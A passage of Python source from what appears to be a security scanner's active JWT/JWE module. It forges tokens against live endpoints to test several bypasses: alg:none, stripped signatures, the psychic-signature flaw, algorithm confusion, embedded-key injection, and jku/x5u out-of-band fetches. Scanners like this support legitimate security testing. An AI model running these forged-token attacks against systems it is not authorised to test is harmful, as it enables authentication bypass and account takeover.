                        notes="RSA keys below 2048 bits violate NIST SP 800-57 / RFC 8725 minimum strength.",
                    ))
            except Exception:
                pass
    return out


def _probe_jwks_and_x5c_confusion(
    ci: CheckInput, client, send_fn, poc_fn, fr, orig_hdr: dict[str, Any],
    claims: dict[str, Any], transport: str, sig_not_verified: bool,
    jwks_cache: dict[str, tuple[str, list[dict[str, Any]]] | None],
    jwks_info_emitted: set[str],
    jwks_audit_done: set[str],
) -> list[Finding]:
    """Probe RS/PS/ES/EdDSA->HS256 algorithm confusion using inline x5c cert and JWKS/OIDC public keys."""
    out: list[Finding] = []
    alg_l = str(orig_hdr.get("alg") or "").lower()
    if not (alg_l.startswith(("rs", "ps", "es")) or alg_l == "eddsa"):
        return out

    # 1) Inline x5c certificate public key -> HS256 confusion
    if not sig_not_verified and "x5c" in orig_hdr:
        for fmt_name, pem_bytes in _x5c_to_pem_variants(orig_hdr):
            conf_hdr = {k: v for k, v in orig_hdr.items() if k != "x5c"}
            conf_hdr["alg"] = "HS256"
            conf_tok = _hs256_sign_bytes(conf_hdr, claims, pem_bytes)
            if _is_ok_200(send_fn(conf_tok, f"jwt_active:x5c_hs_{fmt_name}")):
                out.append(_finding(
                    ci.signature, f"JWT algorithm confusion confirmed via x5c PEM ({fmt_name})",
                    Severity.CRITICAL.value, Confidence.HIGH.value,
                    {"url": fr.url, "pem_format": fmt_name, "transport": transport},
                    endpoint=fr.path, poc=poc_fn(conf_tok),
                    classification="CVE-2016-5431 Algorithm Confusion", methodology="active_x5c_pem_hmac_confusion",
                    notes="Endpoint verified an HS256 token signed with the public key from `x5c`.",
                ))
                return out

    # 2) JWKS public key discovery (cached per origin; OIDC discovery fallback) & ->HS256 test
    p = urlparse(fr.url)
    origin = f"{p.scheme}://{p.netloc}"
    if origin not in jwks_cache:
        jwks_cache[origin] = None
        if hasattr(client, "get"):
            cand_urls = [origin + jp for jp in _JWKS_PATHS]
            oa_jwks = getattr(ci.oauth_a, "jwks_uri", None)
            if oa_jwks and oa_jwks not in cand_urls:
                cand_urls.append(oa_jwks)
            for jurl in cand_urls:
                try:
                    rj = client.get(jurl, reason="jwt_active:jwks_probe")
                except Exception:
                    rj = None
                if rj is not None and rj.status_code == 200 and '"keys"' in (rj.text or ""):
                    try:
                        keys_list = json.loads(rj.text or "{}").get("keys") or []
                    except Exception:
                        keys_list = []
                    jwks_cache[origin] = (urlparse(jurl).path, keys_list if isinstance(keys_list, list) else [])
                    break
            # OIDC discovery fallback if standard paths returned 404
            if jwks_cache[origin] is None:
                try:
                    ro = client.get(origin + "/.well-known/openid-configuration", reason="jwt_active:oidc_disc")
                except Exception:
                    ro = None
                if ro is not None and ro.status_code == 200 and "jwks_uri" in (ro.text or ""):
                    try:
                        juri = json.loads(ro.text or "{}").get("jwks_uri")
                        if juri and str(juri).startswith(origin):
                            rj2 = client.get(str(juri), reason="jwt_active:oidc_jwks")
                            if rj2 is not None and rj2.status_code == 200 and '"keys"' in (rj2.text or ""):
                                keys_list = json.loads(rj2.text or "{}").get("keys") or []
                                jwks_cache[origin] = (urlparse(str(juri)).path, keys_list if isinstance(keys_list, list) else [])
                    except Exception:
                        pass

    cached = jwks_cache.get(origin)
    if not cached:
        return out
    jwks_path, keys_list = cached
    out.extend(_audit_jwks_keys(ci, origin + jwks_path, keys_list, jwks_audit_done))

    conf_hit = False
    if not sig_not_verified:
        for jwk in keys_list[:4]:
            if not isinstance(jwk, dict):
                continue
            variants = (
                _jwk_rsa_to_pem_variants(jwk)
                + _jwk_ec_to_pem_variants(jwk)
                + _jwk_okp_to_pem_variants(jwk)
            )
            for fmt_name, pem_bytes in variants:
                conf_hdr = dict(orig_hdr)
                conf_hdr["alg"] = "HS256"
                conf_tok = _hs256_sign_bytes(conf_hdr, claims, pem_bytes)
                if _is_ok_200(send_fn(conf_tok, f"jwt_active:rs_to_hs_{fmt_name}")):
                    out.append(_finding(
                        ci.signature, f"JWT RS/PS/ES/EdDSA->HS256 algorithm confusion confirmed ({fmt_name})",
                        Severity.CRITICAL.value, Confidence.HIGH.value,
                        {"url": fr.url, "jwks_url": origin + jwks_path, "pem_format": fmt_name},
                        endpoint=fr.path, poc=poc_fn(conf_tok),
                        classification="CVE-2016-5431 Algorithm Confusion",
                        methodology="active_jwks_pem_hmac_confusion",
                        notes="Endpoint verified an HS256 token signed with the public key bytes from JWKS.",
                    ))
                    conf_hit = True
                    break
            if conf_hit:
                break
    if not conf_hit and origin not in jwks_info_emitted:
        jwks_info_emitted.add(origin)
        out.append(_finding(
            ci.signature, f"JWKS public key exposed at {jwks_path} (test RS->HS confusion)",
            Severity.INFO.value, Confidence.HIGH.value,
            {"jwks_url": origin + jwks_path},
            endpoint=jwks_path,
            classification="Exposed JWKS Endpoint", methodology="active_jwks_discovery",
            notes="Public keys exposed at JWKS endpoint; verify asymmetric->HS256 key confusion is rejected.",
        ))
    return out


def _probe_jwe_active(ci: CheckInput, client, flows_a: list[Any]) -> list[Finding]:
    """Actively test 5-part JWE endpoints for alg:none JWS downgrade and empty `dir` CEK."""
    out: list[Finding] = []
    seen_jwe: set[tuple[str, str]] = set()
    for fr, jwe_tok, transport, cookie_name in _extract_flow_jwes(flows_a):
        if not _is_safe_jwt_active_flow(fr):
            continue
        k = (fr.url, transport + ":" + cookie_name)
        if k in seen_jwe or len(seen_jwe) >= 4:
            continue
        seen_jwe.add(k)
        drop_hdrs = frozenset({"authorization"}) if transport == "bearer" else frozenset()
        base_hdrs = clean_req_headers(fr.req_headers, extra_drop=drop_hdrs)

        none_jws = f"{_b64({'alg': 'none', 'typ': 'JWT'})}.{_b64({'sub': 'admin'})}."
        if _is_ok_200(_send_token(client, fr, transport, cookie_name, base_hdrs, none_jws, "jwt_active:jwe_to_none")):
            out.append(_finding(
                ci.signature, "JWE endpoint accepted unencrypted `alg:none` JWS downgrade",
                Severity.CRITICAL.value, Confidence.HIGH.value,
                {"url": fr.url, "transport": transport}, endpoint=fr.path,
                poc=_tok_poc(transport, cookie_name, none_jws),
                classification="JWE-to-JWS Type Confusion", methodology="active_jwe_alg_none_downgrade",
                notes="Endpoint expecting an encrypted 5-part JWE accepted an unsigned 3-part `alg:none` JWS.",
            ))
            continue

        parts = jwe_tok.split(".")
        dir_hdr = _b64({"alg": "dir", "enc": "A128GCM"})
        dir_jwe = f"{dir_hdr}..{parts[2]}.{parts[3]}.{parts[4]}"
        if _is_ok_200(_send_token(client, fr, transport, cookie_name, base_hdrs, dir_jwe, "jwt_active:jwe_dir")):
            out.append(_finding(
                ci.signature, "JWE endpoint accepted `alg:dir` empty-key downgrade",
                Severity.CRITICAL.value, Confidence.HIGH.value,
                {"url": fr.url, "transport": transport}, endpoint=fr.path,
                poc=_tok_poc(transport, cookie_name, dir_jwe),
                classification="JWE Direct Encryption Confusion", methodology="active_jwe_dir_downgrade",
                notes="JWE handler accepted `alg:dir` without asymmetric key decryption.",
            ))
    return out


def run_active(ci: CheckInput) -> list[Finding]:
    """Actively test Bearer, Cookie, Query & Safe-POST JWT/JWE endpoints for RFC 8725 bypasses."""
    out: list[Finding] = []
    flows_a = collect_flows(ci)
    jwt_flows = [item for item in _extract_flow_jwts(flows_a) if _is_safe_jwt_active_flow(item[0])]
    jwe_flows = [item for item in _extract_flow_jwes(flows_a) if _is_safe_jwt_active_flow(item[0])]
    if not jwt_flows and not jwe_flows:
        return out

    client = SafeClient(ci.ctx)
    tested_keys: set[tuple[str, str]] = set()
    jwks_cache: dict[str, tuple[str, list[dict[str, Any]]] | None] = {}
    jwks_info_emitted: set[str] = set()
    jwks_audit_done: set[str] = set()
    try:
        for fr, tok, transport, slot_name in jwt_flows:
            key = (fr.url, transport + ":" + slot_name)
            if key in tested_keys:
                continue
            tested_keys.add(key)

            decoded = _decode_jwt_parts(tok)
            if not decoded:
                continue
            orig_hdr, claims = decoded
            parts = tok.split(".")

            drop_hdrs = frozenset({"authorization"}) if transport == "bearer" else frozenset()
            base_hdrs = clean_req_headers(fr.req_headers, extra_drop=drop_hdrs)
            send_fn = lambda t, rsn, _fr=fr, _tr=transport, _sn=slot_name, _bh=base_hdrs: _send_token(
                client, _fr, _tr, _sn, _bh, t, rsn,
            )
            poc_fn = lambda t, _tr=transport, _sn=slot_name: _tok_poc(_tr, _sn, t)

            # Negative control: a malformed/garbage token (unparseable as a session) must be
            # REJECTED by an auth-gated endpoint. Without this a 200 to a forged token could
            # just be a public endpoint -> false positive. Recording ctrl_status also lets the
            # verification layer promote a real control<->bypass differential to `confirmed`.
            _ctrl_resp = send_fn("invalid.invalid.invalid", "jwt_active:negative_control")
            ctrl_status = getattr(_ctrl_resp, "status_code", None)
            ctrl_gated = bool(_ctrl_resp is not None and not _is_ok_200(_ctrl_resp))

            # 0) Expired & future-nbf replay checks on captured token
            now = time.time()
            exp_val = claims.get("exp")
            if isinstance(exp_val, (int, float)) and exp_val < (now - 5):
                r_exp = send_fn(tok, "jwt_active:expired_replay")
                if _is_ok_200(r_exp):
                    out.append(_finding(
                        ci.signature, "Expired JWT accepted on live endpoint",
                        Severity.HIGH.value, Confidence.HIGH.value,
                        {"url": fr.url, "exp": exp_val, "transport": transport, "status": r_exp.status_code},
                        endpoint=fr.path, poc=poc_fn(tok),
                        classification="JWT Expiration Bypass", methodology="active_expired_jwt_replay",
                        notes="Server accepted an expired JWT whose `exp` claim is in the past.",
                    ))
            nbf_val = claims.get("nbf")
            if isinstance(nbf_val, (int, float)) and nbf_val > (now + 10):
                r_nbf = send_fn(tok, "jwt_active:future_nbf_replay")
                if _is_ok_200(r_nbf):
                    out.append(_finding(
                        ci.signature, "JWT accepted prior to `nbf` (Not Before) timestamp",
                        Severity.MEDIUM.value, Confidence.HIGH.value,
                        {"url": fr.url, "nbf": nbf_val, "transport": transport, "status": r_nbf.status_code},
                        endpoint=fr.path, poc=poc_fn(tok),
                        classification="JWT Not-Before Bypass", methodology="active_future_nbf_replay",
                        notes="Server ignored future `nbf` timestamp and authorized the token early.",
                    ))

            # 1) alg:none (and case variants None, NONE, nOnE)
            for alg_val in ("none", "None", "NONE", "nOnE"):
                forged_none = f"{_b64({'alg': alg_val, 'typ': 'JWT'})}.{_b64(claims)}."
                r = send_fn(forged_none, f"jwt_active:alg_{alg_val}")
                if ctrl_gated and _is_ok_200(r):
                    out.append(_finding(
                        ci.signature, f"JWT alg:{alg_val} accepted on live API endpoint",
                        Severity.CRITICAL.value, Confidence.HIGH.value,
                        {"url": fr.url, "alg": alg_val, "transport": transport, "status": r.status_code, "ctrl_status": ctrl_status},
                        endpoint=fr.path, poc=poc_fn(forged_none),
                        classification="JWT alg:none Signature Bypass", methodology="active_alg_none_probe",
                        notes="Endpoint accepted unsigned alg:none JWT and returned 200 OK.",
                    ))
                    break

            # 2) Blank / stripped signature with original alg
            stripped = f"{parts[0]}.{parts[1]}."
            r_blank = send_fn(stripped, "jwt_active:blank_sig")
            if ctrl_gated and _is_ok_200(r_blank):
                out.append(_finding(
                    ci.signature, "JWT accepted with stripped/blank signature",
                    Severity.CRITICAL.value, Confidence.HIGH.value,
                    {"url": fr.url, "transport": transport, "status": r_blank.status_code, "ctrl_status": ctrl_status},
                    endpoint=fr.path, poc=poc_fn(stripped),
                    classification="JWT Stripped Signature", methodology="active_blank_sig_probe",
                    notes="Server did not require a signature on the token.",
                ))

            # 3) Tamper payload while preserving original signature (signature not verified)
            tampered_claims = dict(claims)
            tampered_claims["janus_tamper"] = "verify_sig"
            if "sub" in tampered_claims:
                tampered_claims["sub"] = f"{tampered_claims['sub']}_tampered"
            tampered_tok = f"{parts[0]}.{_b64(tampered_claims)}.{parts[2]}"
            r_tamper = send_fn(tampered_tok, "jwt_active:tamper_keep_sig")
            sig_not_verified = ctrl_gated and _is_ok_200(r_tamper)
            if sig_not_verified:
                out.append(_finding(
                    ci.signature, "JWT signature not verified (tampered claims accepted)",
                    Severity.CRITICAL.value, Confidence.HIGH.value,
                    {"url": fr.url, "transport": transport, "status": r_tamper.status_code, "ctrl_status": ctrl_status},
                    endpoint=fr.path, poc=poc_fn(tampered_tok),
                    classification="JWT Unverified Signature", methodology="active_claim_tamper_probe",
                    notes="Modified JWT claims with original signature returned 200 OK.",
                ))

            # 4) ECDSA Psychic Signature (CVE-2022-21449): ASN.1 DER r=0, s=0 + raw 64B zero
            alg_l = str(orig_hdr.get("alg") or "").lower()
            if alg_l.startswith("es"):
                for psy_sig in ("MAYCAQACAQA", _b64_bytes(b"\x00" * 64)):
                    psychic = f"{parts[0]}.{_b64(tampered_claims)}.{psy_sig}"
                    if _is_ok_200(send_fn(psychic, "jwt_active:psychic_sig")):
                        out.append(_finding(
                            ci.signature, "JWT ECDSA Psychic Signature bypass (CVE-2022-21449)",
                            Severity.CRITICAL.value, Confidence.HIGH.value,
                            {"url": fr.url, "alg": orig_hdr.get("alg"), "transport": transport},
                            endpoint=fr.path, poc=poc_fn(psychic),
                            classification="CVE-2022-21449 ECDSA Zero Signature", methodology="active_psychic_signature_probe",
                            notes="Zeroed (r=0,s=0) ECDSA signature accepted with tampered claims.",
                        ))
                        break

            # 4b) Live HS256 empty-key bypass (`""`) when signature IS checked
            if not sig_not_verified:
                empty_hdr = dict(orig_hdr)
                empty_hdr["alg"] = "HS256"
                empty_tok = _hs256_sign(empty_hdr, claims, "")
                if _is_ok_200(send_fn(empty_tok, "jwt_active:empty_hmac_key")):
                    out.append(_finding(
                        ci.signature, "JWT accepted HS256 signed with empty/blank secret key",
                        Severity.CRITICAL.value, Confidence.HIGH.value,
                        {"url": fr.url, "orig_alg": orig_hdr.get("alg"), "transport": transport},
                        endpoint=fr.path, poc=poc_fn(empty_tok),
                        classification="Blank HMAC Secret Bypass", methodology="active_empty_hmac_key_probe",
                        notes="Endpoint accepted an HS256 token signed with an empty byte string secret.",
                    ))

            # 5) kid path traversal, SQLi & OOB SSRF
            out.extend(_probe_kid_vectors(ci, send_fn, poc_fn, fr, orig_hdr, claims, transport, sig_not_verified))

            # 5b) Embedded RSA/EC/Ed25519 JWK (CVE-2018-0114), self-signed x5c, & active RFC 7515 `crit` enforcement
            if not sig_not_verified and (alg_l.startswith(("rs", "ps", "es")) or alg_l == "eddsa"):
                if alg_l == "eddsa":
                    jwk_tok = _ephemeral_jwk_eddsa_token(orig_hdr, claims)
                elif alg_l.startswith("es"):
                    jwk_tok = _ephemeral_jwk_es256_token(orig_hdr, claims)
                else:
                    jwk_tok = _ephemeral_jwk_rs256_token(orig_hdr, claims)
                if jwk_tok and _is_ok_200(send_fn(jwk_tok, "jwt_active:embedded_jwk")):
                    out.append(_finding(
                        ci.signature, "JWT embedded JWK header trusted (CVE-2018-0114)",
                        Severity.CRITICAL.value, Confidence.HIGH.value,
                        {"url": fr.url, "alg": orig_hdr.get("alg"), "transport": transport},
                        endpoint=fr.path, poc=poc_fn(jwk_tok),
                        classification="Embedded JWK Key Injection", methodology="active_ephemeral_jwk_header_probe",
                        notes="Endpoint verified signature against an untrusted `jwk` embedded inside the JWT header.",
                    ))
                    # Check if server ALSO ignores unrecognized RFC 7515 `crit` extension headers
                    crit_tok = _ephemeral_jwk_rs256_token(
                        orig_hdr, claims, extra_hdr={"crit": ["ar_unknown_crit"], "ar_unknown_crit": True},
                    )
                    if crit_tok and _is_ok_200(send_fn(crit_tok, "jwt_active:crit_ignored")):
                        out.append(_finding(
                            ci.signature, "JWT RFC 7515 `crit` unsupported extension ignored",
                            Severity.MEDIUM.value, Confidence.HIGH.value,
                            {"url": fr.url, "crit": ["ar_unknown_crit"], "transport": transport},
                            endpoint=fr.path, poc=poc_fn(crit_tok),
                            classification="RFC 7515 Critical Header Bypass", methodology="active_crit_unknown_extension_probe",
                            notes="Server accepted an unrecognized extension listed in `crit` instead of rejecting per RFC 7515 §4.1.11.",
                        ))

                x5c_tok = _ephemeral_x5c_rs256_token(orig_hdr, claims)
                if x5c_tok and _is_ok_200(send_fn(x5c_tok, "jwt_active:embedded_x5c")):
                    out.append(_finding(
                        ci.signature, "JWT self-signed `x5c` certificate header trusted",
                        Severity.CRITICAL.value, Confidence.HIGH.value,
                        {"url": fr.url, "alg": orig_hdr.get("alg"), "transport": transport},
                        endpoint=fr.path, poc=poc_fn(x5c_tok),
                        classification="Untrusted x5c Certificate Injection", methodology="active_ephemeral_x5c_header_probe",
                        notes="Endpoint verified signature using a self-signed certificate embedded in the `x5c` JWT header.",
                    ))

            # 5c) jku / x5u OOB callback probe + userinfo `@` allowlist bypass when OOB manager is active
            oob = getattr(ci.ctx, "oob", None)
            if oob and oob.active and ("jku" in orig_hdr or "x5u" in orig_hdr):
                fld = "jku" if "jku" in orig_hdr else "x5u"
                oob_url, oob_tok = oob.generate_url(f"jwt_{fld}")
                candidates_oob = [f"{oob_url}/jwks.json"]
                orig_host = urlparse(str(orig_hdr.get(fld) or "")).netloc
                oob_parsed = urlparse(oob_url)
                if orig_host and oob_parsed.netloc:
                    candidates_oob.append(f"{oob_parsed.scheme}://{orig_host}@{oob_parsed.netloc}{oob_parsed.path}/jwks.json")
                for oob_cand in candidates_oob:
                    oob_hdr = dict(orig_hdr)
                    oob_hdr[fld] = oob_cand
                    jku_tok = f"{_b64(oob_hdr)}.{parts[1]}.{parts[2]}"
                    send_fn(jku_tok, f"jwt_active:oob_{fld}")
                    hits = oob.poll_token(oob_tok)
                    if hits:
                        out.append(_finding(
                            ci.signature, f"JWT '{fld}' triggered Out-of-Band HTTP fetch",
                            Severity.HIGH.value, Confidence.HIGH.value,
                            {"url": fr.url, "field": fld, "oob_url": oob_cand, "hits": len(hits)},
                            endpoint=fr.path, poc=poc_fn(jku_tok),
                            classification=f"JWT {fld} Remote Key Fetch (SSRF)", methodology="active_oob_jku_x5u_probe",
                            notes=f"Server fetched remote {fld} URL — confirms SSRF / remote key lookup.",
                        ))
                        break

            # 6) JWKS + inline x5c + OIDC discovery public-key -> HS256 algorithm confusion & JWKS material audit
            out.extend(_probe_jwks_and_x5c_confusion(
                ci, client, send_fn, poc_fn, fr, orig_hdr, claims,
                transport, sig_not_verified, jwks_cache, jwks_info_emitted, jwks_audit_done,
            ))

            if len(tested_keys) >= 12:
                break

        out.extend(_probe_jwe_active(ci, client, flows_a))
    finally:
        client.close()
    return out


def run(ci: CheckInput) -> list[Finding]:
    if ci.signature.get("detector_fn") == "active":
        return run_active(ci)
    return run_passive(ci)
